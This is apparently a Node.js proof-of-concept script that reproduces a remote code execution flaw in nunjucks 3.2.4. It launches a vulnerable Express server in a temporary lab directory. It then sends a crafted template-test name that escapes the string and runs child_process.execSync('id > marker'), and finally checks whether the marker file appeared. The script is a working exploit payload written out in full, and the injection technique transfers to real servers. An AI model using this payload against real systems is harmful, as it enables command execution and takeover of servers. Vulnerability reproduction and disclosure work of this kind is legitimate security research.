import { spawn } from "node:child_process";
import { existsSync, mkdtempSync, readFileSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import { request } from "node:http";
import { networkInterfaces, tmpdir } from "node:os";
import { join, resolve } from "node:path";

const nodeModulesDir = process.env.NUNJUCKS_NODE_MODULES;
const packageJsonPath = nodeModulesDir ? join(nodeModulesDir, "nunjucks/package.json") : "";
if (!packageJsonPath || !existsSync(packageJsonPath)) {
  console.error(
    "Set NUNJUCKS_NODE_MODULES to a node_modules containing nunjucks@3.2.4 and express",
  );
  process.exit(1);
}
const installedVersion = JSON.parse(readFileSync(packageJsonPath, "utf8")).version;
if (installedVersion !== "3.2.4") {
  console.error(`Expected nunjucks@3.2.4, found ${installedVersion}`);
  process.exit(1);
}
if (!existsSync(join(nodeModulesDir, "express/package.json"))) {
  console.error("The NUNJUCKS_NODE_MODULES directory also needs express installed");
  process.exit(1);
}

const hostAddress =
  Object.values(networkInterfaces())
    .flat()
    .find((entry) => entry && entry.family === "IPv4" && !entry.internal)?.address ?? "127.0.0.1";
const port = Number(process.env.NUNJUCKS_PORT ?? 33224);
const base = `http://${hostAddress}:${port}`;
const lab = mkdtempSync(join(tmpdir(), "nunjucks-compile-is-repro-"));
const marker = join(lab, "rce-proof.txt");
symlinkSync(resolve(nodeModulesDir), join(lab, "node_modules"), "dir");

writeFileSync(
  join(lab, "server.mjs"),
  `import express from "express";
import nunjucks from "nunjucks";

const app = express();
const env = nunjucks.configure({ autoescape: true });
app.get("/render", (req, res) => {
  const testName = String(req.query.name ?? "");
  const source = "{{ 1 is " + JSON.stringify(testName) + " }}";
  res.type("text/plain").send(env.renderString(source, {}));
});
app.listen(Number(process.env.PORT), process.env.BIND_HOST, () => {
  console.log("READY " + process.env.PUBLIC_BASE);
});
`,
);

const child = spawn(process.execPath, [join(lab, "server.mjs")], {
  cwd: lab,
  env: {
    ...process.env,
    NODE_ENV: "production",
    PORT: String(port),
    BIND_HOST: hostAddress,
    PUBLIC_BASE: base,
  },
  stdio: ["ignore", "pipe", "pipe"],
});
let serverOutput = "";
child.stdout.on("data", (chunk) => {
  serverOutput += chunk;
});
child.stderr.on("data", (chunk) => {
  serverOutput += chunk;
});

const get = (path) =>
  new Promise((resolveRequest, rejectRequest) => {
    const req = request({ host: hostAddress, port, path, method: "GET" }, (response) => {
      let body = "";
      response.on("data", (chunk) => {
        body += chunk;
      });
      response.on("end", () => {
        resolveRequest({ status: response.statusCode, body });
      });
    });
    req.on("error", rejectRequest);
    req.end();
  });

try {
  const deadline = Date.now() + 15000;
  while (Date.now() < deadline && !serverOutput.includes("READY ")) {
    if (child.exitCode !== null) break;
    await new Promise((resolveWait) => setTimeout(resolveWait, 100));
  }
  if (!serverOutput.includes("READY ")) throw new Error(`Server did not start: ${serverOutput}`);
  console.log(`nunjucks=${installedVersion} express listening=${base}`);

  const payload = `defined"),process.getBuiltinModule("child_process").execSync("id > ${marker}"),env.getTest("defined`;
  const response = await get(`/render?name=${encodeURIComponent(payload)}`);
  console.log(`request=GET /render?name=${encodeURIComponent(payload)}`);
  console.log(`status=${response.status}`);
  console.log(`body=${JSON.stringify(response.body)}`);
  console.log(`markerExists=${existsSync(marker)}`);
  console.log(
    `markerContent=${JSON.stringify(existsSync(marker) ? readFileSync(marker, "utf8") : "")}`,
  );
} finally {
  child.kill("SIGTERM");
  await new Promise((resolveExit) => {
    const timer = setTimeout(() => {
      child.kill("SIGKILL");
      resolveExit();
    }, 3000);
    child.once("exit", () => {
      clearTimeout(timer);
      resolveExit();
    });
  });
  rmSync(lab, { recursive: true, force: true });
}
